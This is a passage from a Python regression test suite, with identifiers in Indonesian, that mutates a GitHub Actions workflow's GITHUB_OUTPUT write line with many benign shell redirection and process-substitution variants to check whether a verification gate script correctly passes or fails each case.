                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru57 = isi_aksi57.replace(
            baris_tulis57,
            baris_tulis57.replace(
                'echo "tag_mentah=$TAG"',
                '(( echo "tag_mentah=$TAG"))'), 1)
    assert isi_baru57 != isi_aksi57, \
        "suntikan aksi57 tidak menembak"
    with open(berkas_aksi57, "w", encoding="utf-8") as f:
        f.write(isi_baru57)
    rc, out = jalan(hitung, [sys.executable, GERBANG, "--semua"])
    periksa("teks mirip echo di dalam aritmetika tak terkredit: "
            "gerbang gagal (Audit 930)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(hitung, ignore_errors=True)

    subbanyak = klon(tmp, "subbanyak")
    berkas_aksi58 = os.path.join(
        subbanyak, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi58, encoding="utf-8") as f:
        isi_aksi58 = f.read()
    baris_tulis58 = [b for b in isi_aksi58.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru58 = isi_aksi58.replace(
            baris_tulis58,
            baris_tulis58.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat >> "$GITHUB_OUTPUT"; echo x '
                '> /dev/null)'), 1)
    assert isi_baru58 != isi_aksi58, \
        "suntikan aksi58 tidak menembak"
    with open(berkas_aksi58, "w", encoding="utf-8") as f:
        f.write(isi_baru58)
    rc, out = jalan(subbanyak, [sys.executable, GERBANG, "--semua"])
    periksa("penulis pertama isi substitusi yang berlaku: gerbang "
            "lolos (Audit 931)", rc == 0)
    shutil.rmtree(subbanyak, ignore_errors=True)

    subkuras = klon(tmp, "subkuras")
    berkas_aksi59 = os.path.join(
        subkuras, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi59, encoding="utf-8") as f:
        isi_aksi59 = f.read()
    baris_tulis59 = [b for b in isi_aksi59.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru59 = isi_aksi59.replace(
            baris_tulis59,
            baris_tulis59.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru59 != isi_aksi59, \
        "suntikan aksi59 tidak menembak"
    with open(berkas_aksi59, "w", encoding="utf-8") as f:
        f.write(isi_baru59)
    rc, out = jalan(subkuras, [sys.executable, GERBANG, "--semua"])
    periksa("penulis kedua kehabisan stdin tak terkredit: gerbang "
            "gagal (Audit 931)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subkuras, ignore_errors=True)

    kurungekspansi = klon(tmp, "kurungekspansi")
    berkas_aksi60 = os.path.join(
        kurungekspansi, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi60, encoding="utf-8") as f:
        isi_aksi60 = f.read()
    baris_tulis60 = [b for b in isi_aksi60.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru60 = isi_aksi60.replace(
            baris_tulis60,
            baris_tulis60.replace(
                'echo "tag_mentah=$TAG"',
                '{ echo "tag_mentah=$TAG" {a,b}c; }'), 1)
    assert isi_baru60 != isi_aksi60, \
        "suntikan aksi60 tidak menembak"
    with open(berkas_aksi60, "w", encoding="utf-8") as f:
        f.write(isi_baru60)
    rc, out = jalan(kurungekspansi,
                    [sys.executable, GERBANG, "--semua"])
    periksa("kurung tutup ekspansi kurung bukan kurung argumen "
            "yatim: gerbang lolos (Audit 933)", rc == 0)
    shutil.rmtree(kurungekspansi, ignore_errors=True)

    kurungtempel = klon(tmp, "kurungtempel2")
    berkas_aksi61 = os.path.join(
        kurungtempel, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi61, encoding="utf-8") as f:
        isi_aksi61 = f.read()
    baris_tulis61 = [b for b in isi_aksi61.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru61 = isi_aksi61.replace(
            baris_tulis61,
            baris_tulis61.replace(
                'echo "tag_mentah=$TAG"',
                '{ echo "tag_mentah=$TAG" x}; }'), 1)
    assert isi_baru61 != isi_aksi61, \
        "suntikan aksi61 tidak menembak"
    with open(berkas_aksi61, "w", encoding="utf-8") as f:
        f.write(isi_baru61)
    rc, out = jalan(kurungtempel,
                    [sys.executable, GERBANG, "--semua"])
    periksa("kurung menempel kata tanpa redirect sendiri sah "
            "bila penutup mengikuti: gerbang lolos (Audit 933)",
            rc == 0)
    shutil.rmtree(kurungtempel, ignore_errors=True)

    subberkas = klon(tmp, "subberkas")
    berkas_aksi62 = os.path.join(
        subberkas, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi62, encoding="utf-8") as f:
        isi_aksi62 = f.read()
    baris_tulis62 = [b for b in isi_aksi62.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru62 = isi_aksi62.replace(
            baris_tulis62,
            baris_tulis62.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat /tmp/berkas > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru62 != isi_aksi62, \
        "suntikan aksi62 tidak menembak"
    with open(berkas_aksi62, "w", encoding="utf-8") as f:
        f.write(isi_baru62)
    rc, out = jalan(subberkas, [sys.executable, GERBANG, "--semua"])
    periksa("pembaca berargumen berkas tak menguras stdin: "
            "gerbang lolos (Audit 934)", rc == 0)
    shutil.rmtree(subberkas, ignore_errors=True)

    sublingkar = klon(tmp, "sublingkar")
    berkas_aksi63 = os.path.join(
        sublingkar, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi63, encoding="utf-8") as f:
        isi_aksi63 = f.read()
    baris_tulis63 = [b for b in isi_aksi63.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru63 = isi_aksi63.replace(
            baris_tulis63,
            baris_tulis63.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(while read l; do echo "$l" > /dev/null; '
                'done; cat >> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru63 != isi_aksi63, \
        "suntikan aksi63 tidak menembak"
    with open(berkas_aksi63, "w", encoding="utf-8") as f:
        f.write(isi_baru63)
    rc, out = jalan(sublingkar, [sys.executable, GERBANG, "--semua"])
    periksa("lingkar while-read menguras stdin: penulis pembaca "
            "sesudahnya tak terkredit (Audit 935)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(sublingkar, ignore_errors=True)

    kurungtikus = klon(tmp, "kurungtikus")
    berkas_aksi64 = os.path.join(
        kurungtikus, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi64, encoding="utf-8") as f:
        isi_aksi64 = f.read()
    baris_tulis64 = [b for b in isi_aksi64.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru64 = isi_aksi64.replace(
            baris_tulis64,
            baris_tulis64.replace(
                'echo "tag_mentah=$TAG"',
                '{ echo "tag_mentah=$TAG" {a`echo }` }'), 1)
    assert isi_baru64 != isi_aksi64, \
        "suntikan aksi64 tidak menembak"
    with open(berkas_aksi64, "w", encoding="utf-8") as f:
        f.write(isi_baru64)
    rc, out = jalan(kurungtikus, [sys.executable, GERBANG, "--semua"])
    periksa("kurung buka kata sebelumnya tak menyerap kurung "
            "yatim sesudah backtick: gerbang gagal (Audit 936)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(kurungtikus, ignore_errors=True)

    subbungkus = klon(tmp, "subbungkus")
    berkas_aksi65 = os.path.join(
        subbungkus, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi65, encoding="utf-8") as f:
        isi_aksi65 = f.read()
    baris_tulis65 = [b for b in isi_aksi65.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru65 = isi_aksi65.replace(
            baris_tulis65,
            baris_tulis65.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(LC_ALL=C cat > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru65 != isi_aksi65, \
        "suntikan aksi65 tidak menembak"
    with open(berkas_aksi65, "w", encoding="utf-8") as f:
        f.write(isi_baru65)
    rc, out = jalan(subbungkus, [sys.executable, GERBANG, "--semua"])
    periksa("penguras berawalan variabel lingkungan tetap "
            "menguras: gerbang gagal (Audit 937)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subbungkus, ignore_errors=True)

    subopsi = klon(tmp, "subopsi")
    berkas_aksi66 = os.path.join(
        subopsi, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi66, encoding="utf-8") as f:
        isi_aksi66 = f.read()
    baris_tulis66 = [b for b in isi_aksi66.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru66 = isi_aksi66.replace(
            baris_tulis66,
            baris_tulis66.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(sort -k 2 > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru66 != isi_aksi66, \
        "suntikan aksi66 tidak menembak"
    with open(berkas_aksi66, "w", encoding="utf-8") as f:
        f.write(isi_baru66)
    rc, out = jalan(subopsi, [sys.executable, GERBANG, "--semua"])
    periksa("nilai opsi sort -k bukan operand berkas: gerbang "
            "gagal (Audit 938)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subopsi, ignore_errors=True)

    subkutip = klon(tmp, "subkutip")
    berkas_aksi67 = os.path.join(
        subkutip, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi67, encoding="utf-8") as f:
        isi_aksi67 = f.read()
    baris_tulis67 = [b for b in isi_aksi67.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru67 = isi_aksi67.replace(
            baris_tulis67,
            baris_tulis67.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat "a>b" > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru67 != isi_aksi67, \
        "suntikan aksi67 tidak menembak"
    with open(berkas_aksi67, "w", encoding="utf-8") as f:
        f.write(isi_baru67)
    rc, out = jalan(subkutip, [sys.executable, GERBANG, "--semua"])
    periksa("operand berkutip memuat > adalah berkas, bukan "
            "redirect: gerbang lolos (Audit 939)", rc == 0)
    shutil.rmtree(subkutip, ignore_errors=True)

    subkunci = klon(tmp, "subkunci")
    berkas_aksi68 = os.path.join(
        subkunci, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi68, encoding="utf-8") as f:
        isi_aksi68 = f.read()
    baris_tulis68 = [b for b in isi_aksi68.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru68 = isi_aksi68.replace(
            baris_tulis68,
            baris_tulis68.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(for i in 1; do cat > /dev/null; done; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru68 != isi_aksi68, \
        "suntikan aksi68 tidak menembak"
    with open(berkas_aksi68, "w", encoding="utf-8") as f:
        f.write(isi_baru68)
    rc, out = jalan(subkunci, [sys.executable, GERBANG, "--semua"])
    periksa("penguras di badan lingkar sesudah do tetap "
            "menguras: gerbang gagal (Audit 940)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subkunci, ignore_errors=True)

    subputus = klon(tmp, "subputus")
    berkas_aksi69 = os.path.join(
        subputus, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi69, encoding="utf-8") as f:
        isi_aksi69 = f.read()
    baris_tulis69 = [b for b in isi_aksi69.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru69 = isi_aksi69.replace(
            baris_tulis69,
            baris_tulis69.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(while read l; do break; done; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru69 != isi_aksi69, \
        "suntikan aksi69 tidak menembak"
    with open(berkas_aksi69, "w", encoding="utf-8") as f:
        f.write(isi_baru69)
    rc, out = jalan(subputus, [sys.executable, GERBANG, "--semua"])
    periksa("break mengakhiri lingkar baca lebih awal: penulis "
            "tetap menulis sisa stdin (Audit 941)", rc == 0)
    shutil.rmtree(subputus, ignore_errors=True)

    subdone = klon(tmp, "subdone")
    berkas_aksi70 = os.path.join(
        subdone, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi70, encoding="utf-8") as f:
        isi_aksi70 = f.read()
    baris_tulis70 = [b for b in isi_aksi70.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru70 = isi_aksi70.replace(
            baris_tulis70,
            baris_tulis70.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(while read l; do echo "$l" > /dev/null; '
                "'done'; cat >> \"$GITHUB_OUTPUT\"; done)"), 1)
    assert isi_baru70 != isi_aksi70, \
        "suntikan aksi70 tidak menembak"
    with open(berkas_aksi70, "w", encoding="utf-8") as f:
        f.write(isi_baru70)
    rc, out = jalan(subdone, [sys.executable, GERBANG, "--semua"])
    periksa("'done' berkutip adalah perintah biasa di badan "
            "lingkar: gerbang lolos (Audit 942)", rc == 0)
    shutil.rmtree(subdone, ignore_errors=True)

    subenv = klon(tmp, "subenv")
    berkas_aksi71 = os.path.join(
        subenv, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi71, encoding="utf-8") as f:
        isi_aksi71 = f.read()
    baris_tulis71 = [b for b in isi_aksi71.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru71 = isi_aksi71.replace(
            baris_tulis71,
            baris_tulis71.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(env -i cat > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru71 != isi_aksi71, \
        "suntikan aksi71 tidak menembak"
    with open(berkas_aksi71, "w", encoding="utf-8") as f:
        f.write(isi_baru71)
    rc, out = jalan(subenv, [sys.executable, GERBANG, "--semua"])
    periksa("penguras di balik opsi env tetap menguras: gerbang "
            "gagal (Audit 951)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subenv, ignore_errors=True)

    subkutipsebagian = klon(tmp, "subkutipsebagian")
    berkas_aksi72 = os.path.join(
        subkutipsebagian, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi72, encoding="utf-8") as f:
        isi_aksi72 = f.read()
    baris_tulis72 = [b for b in isi_aksi72.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru72 = isi_aksi72.replace(
            baris_tulis72,
            baris_tulis72.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat a">b" > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru72 != isi_aksi72, \
        "suntikan aksi72 tidak menembak"
    with open(berkas_aksi72, "w", encoding="utf-8") as f:
        f.write(isi_baru72)
    rc, out = jalan(subkutipsebagian, [sys.executable, GERBANG,
                                       "--semua"])
    periksa("operand berkutip sebagian memuat > adalah berkas, "
            "bukan redirect: gerbang lolos (Audit 952)", rc == 0)
    shutil.rmtree(subkutipsebagian, ignore_errors=True)

    subpycache = klon(tmp, "subpycache")
    folder_cache = os.path.join(subpycache, "tools", "__pycache__")
    os.makedirs(folder_cache)
    with open(os.path.join(folder_cache,
                           "verifikasi-patch.cpython-311.pyc"),
              "wb") as f:
        f.write(b"\x42\x0d\x0d\x0a" + b"\x00" * 32)
    rc, out = jalan(subpycache, [sys.executable, GERBANG, "--semua"])
    periksa("sisa __pycache__ tak mengubah vonis gerbang: lolos "
            "(Audit 954)", rc == 0)
    shutil.rmtree(subpycache, ignore_errors=True)

    subbungkusnilai = klon(tmp, "subbungkusnilai")
    berkas_aksi73 = os.path.join(
        subbungkusnilai, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi73, encoding="utf-8") as f:
        isi_aksi73 = f.read()
    baris_tulis73 = [b for b in isi_aksi73.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru73 = isi_aksi73.replace(
            baris_tulis73,
            baris_tulis73.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(nice -n 5 cat > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru73 != isi_aksi73, \
        "suntikan aksi73 tidak menembak"
    with open(berkas_aksi73, "w", encoding="utf-8") as f:
        f.write(isi_baru73)
    rc, out = jalan(subbungkusnilai,
                    [sys.executable, GERBANG, "--semua"])
    periksa("nilai opsi pembungkus bukan perintah: penguras di "
            "balik nice -n tetap menguras, gerbang gagal "
            "(Audit 957)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subbungkusnilai, ignore_errors=True)

    subteekutip = klon(tmp, "subteekutip")
    berkas_aksi74 = os.path.join(
        subteekutip, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi74, encoding="utf-8") as f:
        isi_aksi74 = f.read()
    baris_tulis74 = [b for b in isi_aksi74.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru74 = isi_aksi74.replace(
            baris_tulis74,
            baris_tulis74.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(tee "keluaran.txt" > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru74 != isi_aksi74, \
        "suntikan aksi74 tidak menembak"
    with open(berkas_aksi74, "w", encoding="utf-8") as f:
        f.write(isi_baru74)
    rc, out = jalan(subteekutip,
                    [sys.executable, GERBANG, "--semua"])
    periksa("operand tee berkutip tetap keluaran: tee tetap "
            "menguras, gerbang gagal (Audit 958)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subteekutip, ignore_errors=True)

    submerekat = klon(tmp, "submerekat")
    berkas_aksi75 = os.path.join(
        submerekat, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi75, encoding="utf-8") as f:
        isi_aksi75 = f.read()
    baris_tulis75 = [b for b in isi_aksi75.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru75 = isi_aksi75.replace(
            baris_tulis75,
            baris_tulis75.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat keluaran.txt>log1; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru75 != isi_aksi75, \
        "suntikan aksi75 tidak menembak"
    with open(berkas_aksi75, "w", encoding="utf-8") as f:
        f.write(isi_baru75)
    rc, out = jalan(submerekat,
                    [sys.executable, GERBANG, "--semua"])
    periksa("operand merekat ke redirect adalah berkas yang "
            "dibaca: penulis tetap menerima stdin, gerbang "
            "lolos (Audit 959)", rc == 0)
    shutil.rmtree(submerekat, ignore_errors=True)

    subenvs = klon(tmp, "subenvs")
    berkas_aksi76 = os.path.join(
        subenvs, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi76, encoding="utf-8") as f:
        isi_aksi76 = f.read()
    baris_tulis76 = [b for b in isi_aksi76.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru76 = isi_aksi76.replace(
            baris_tulis76,
            baris_tulis76.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(env -S cat > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru76 != isi_aksi76, \
        "suntikan aksi76 tidak menembak"
    with open(berkas_aksi76, "w", encoding="utf-8") as f:
        f.write(isi_baru76)
    rc, out = jalan(subenvs, [sys.executable, GERBANG, "--semua"])
    periksa("nilai env -S adalah perintah yang dijalankan: "
            "tetap menguras, gerbang gagal (Audit 960)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subenvs, ignore_errors=True)

    subcommandv = klon(tmp, "subcommandv")
    berkas_aksi77 = os.path.join(
        subcommandv, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi77, encoding="utf-8") as f:
        isi_aksi77 = f.read()
    baris_tulis77 = [b for b in isi_aksi77.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru77 = isi_aksi77.replace(
            baris_tulis77,
            baris_tulis77.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(command -v cat > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru77 != isi_aksi77, \
        "suntikan aksi77 tidak menembak"
    with open(berkas_aksi77, "w", encoding="utf-8") as f:
        f.write(isi_baru77)
    rc, out = jalan(subcommandv,
                    [sys.executable, GERBANG, "--semua"])
    periksa("command -v hanya bertanya, tak menjalankan: "
            "penulis tetap menerima stdin, gerbang lolos "
            "(Audit 961)", rc == 0)
    shutil.rmtree(subcommandv, ignore_errors=True)

    subxargsa = klon(tmp, "subxargsa")
    berkas_aksi78 = os.path.join(
        subxargsa, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi78, encoding="utf-8") as f:
        isi_aksi78 = f.read()
    baris_tulis78 = [b for b in isi_aksi78.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru78 = isi_aksi78.replace(
            baris_tulis78,
            baris_tulis78.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(xargs -a daftar cat > /dev/null; cat '
                '>> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru78 != isi_aksi78, \
        "suntikan aksi78 tidak menembak"
    with open(berkas_aksi78, "w", encoding="utf-8") as f:
        f.write(isi_baru78)
    rc, out = jalan(subxargsa, [sys.executable, GERBANG, "--semua"])
    periksa("item xargs -a dari berkas bernama: anak tetap "
            "mewarisi stdin bersama dan dinilai normal, "
            "cat menguras: gerbang gagal "
            "(Audit 2670, membalik 962)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subxargsa, ignore_errors=True)

    subenvsredir = klon(tmp, "subenvsredir")
    berkas_aksi79 = os.path.join(
        subenvsredir, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi79, encoding="utf-8") as f:
        isi_aksi79 = f.read()
    baris_tulis79 = [b for b in isi_aksi79.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru79 = isi_aksi79.replace(
            baris_tulis79,
            baris_tulis79.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(env -S 'cat > /dev/null'; cat "
                ">> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru79 != isi_aksi79, \
        "suntikan aksi79 tidak menembak"
    with open(berkas_aksi79, "w", encoding="utf-8") as f:
        f.write(isi_baru79)
    rc, out = jalan(subenvsredir,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect di dalam string env -S adalah operand "
            "harfiah: penulis tetap menerima stdin, gerbang "
            "lolos (Audit 963)", rc == 0)
    shutil.rmtree(subenvsredir, ignore_errors=True)

    subenvsarang = klon(tmp, "subenvsarang")
    berkas_aksi80 = os.path.join(
        subenvsarang, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi80, encoding="utf-8") as f:
        isi_aksi80 = f.read()
    baris_tulis80 = [b for b in isi_aksi80.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru80 = isi_aksi80.replace(
            baris_tulis80,
            baris_tulis80.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(env -S 'env -S cat > x'; cat "
                ">> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru80 != isi_aksi80, \
        "suntikan aksi80 tidak menembak"
    with open(berkas_aksi80, "w", encoding="utf-8") as f:
        f.write(isi_baru80)
    rc, out = jalan(subenvsarang,
                    [sys.executable, GERBANG, "--semua"])
    periksa("batas argv diwariskan di env -S bersarang: "
            "redirect string terdalam tetap operand, gerbang "
            "lolos (Audit 964)", rc == 0)
    shutil.rmtree(subenvsarang, ignore_errors=True)

    subredirdepan = klon(tmp, "subredirdepan")
    berkas_aksi81 = os.path.join(
        subredirdepan, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi81, encoding="utf-8") as f:
        isi_aksi81 = f.read()
    baris_tulis81 = [b for b in isi_aksi81.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru81 = isi_aksi81.replace(
            baris_tulis81,
            baris_tulis81.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(> /dev/null cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru81 != isi_aksi81, \
        "suntikan aksi81 tidak menembak"
    with open(berkas_aksi81, "w", encoding="utf-8") as f:
        f.write(isi_baru81)
    rc, out = jalan(subredirdepan,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect di depan perintah tidak lagi menyembunyikan "
            "pembaca: penulis menguras stdin, gerbang gagal "
            "(Audit 965)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subredirdepan, ignore_errors=True)

    subtawar = klon(tmp, "subtawar")
    berkas_aksi82 = os.path.join(
        subtawar, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi82, encoding="utf-8") as f:
        isi_aksi82 = f.read()
    baris_tulis82 = [b for b in isi_aksi82.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru82 = isi_aksi82.replace(
            baris_tulis82,
            baris_tulis82.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(nice A=1 cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru82 != isi_aksi82, \
        "suntikan aksi82 tidak menembak"
    with open(berkas_aksi82, "w", encoding="utf-8") as f:
        f.write(isi_baru82)
    rc, out = jalan(subtawar,
                    [sys.executable, GERBANG, "--semua"])
    periksa("penetapan sesudah pembungkus non-env adalah nama "
            "program: gerbang lolos (Audit 966)", rc == 0)
    shutil.rmtree(subtawar, ignore_errors=True)

    subredfd = klon(tmp, "subredfd")
    berkas_aksi83 = os.path.join(
        subredfd, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi83, encoding="utf-8") as f:
        isi_aksi83 = f.read()
    baris_tulis83 = [b for b in isi_aksi83.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru83 = isi_aksi83.replace(
            baris_tulis83,
            baris_tulis83.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(3> /dev/null cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru83 != isi_aksi83, \
        "suntikan aksi83 tidak menembak"
    with open(berkas_aksi83, "w", encoding="utf-8") as f:
        f.write(isi_baru83)
    rc, out = jalan(subredfd,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect ber-fd di depan perintah tidak lagi "
            "menyembunyikan pembaca: gerbang gagal (Audit 967)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subredfd, ignore_errors=True)

    subrednilai = klon(tmp, "subrednilai")
    berkas_aksi84 = os.path.join(
        subrednilai, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi84, encoding="utf-8") as f:
        isi_aksi84 = f.read()
    baris_tulis84 = [b for b in isi_aksi84.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru84 = isi_aksi84.replace(
            baris_tulis84,
            baris_tulis84.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(timeout -s > /dev/null KILL 5 cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru84 != isi_aksi84, \
        "suntikan aksi84 tidak menembak"
    with open(berkas_aksi84, "w", encoding="utf-8") as f:
        f.write(isi_baru84)
    rc, out = jalan(subrednilai,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect yang menyela nilai opsi tidak lagi "
            "menelan perintah: gerbang gagal (Audit 968)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subrednilai, ignore_errors=True)

    subenvtawar = klon(tmp, "subenvtawar")
    berkas_aksi85 = os.path.join(
        subenvtawar, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi85, encoding="utf-8") as f:
        isi_aksi85 = f.read()
    baris_tulis85 = [b for b in isi_aksi85.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru85 = isi_aksi85.replace(
            baris_tulis85,
            baris_tulis85.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(nice env A=1 cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru85 != isi_aksi85, \
        "suntikan aksi85 tidak menembak"
    with open(berkas_aksi85, "w", encoding="utf-8") as f:
        f.write(isi_baru85)
    rc, out = jalan(subenvtawar,
                    [sys.executable, GERBANG, "--semua"])
    periksa("env sesudah pembungkus memulihkan penetapan: "
            "penulis menguras stdin, gerbang gagal (Audit 969)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subenvtawar, ignore_errors=True)

    subbungkusbaru = klon(tmp, "subbungkusbaru")
    berkas_aksi86 = os.path.join(
        subbungkusbaru, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi86, encoding="utf-8") as f:
        isi_aksi86 = f.read()
    baris_tulis86 = [b for b in isi_aksi86.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru86 = isi_aksi86.replace(
            baris_tulis86,
            baris_tulis86.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(setsid cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru86 != isi_aksi86, \
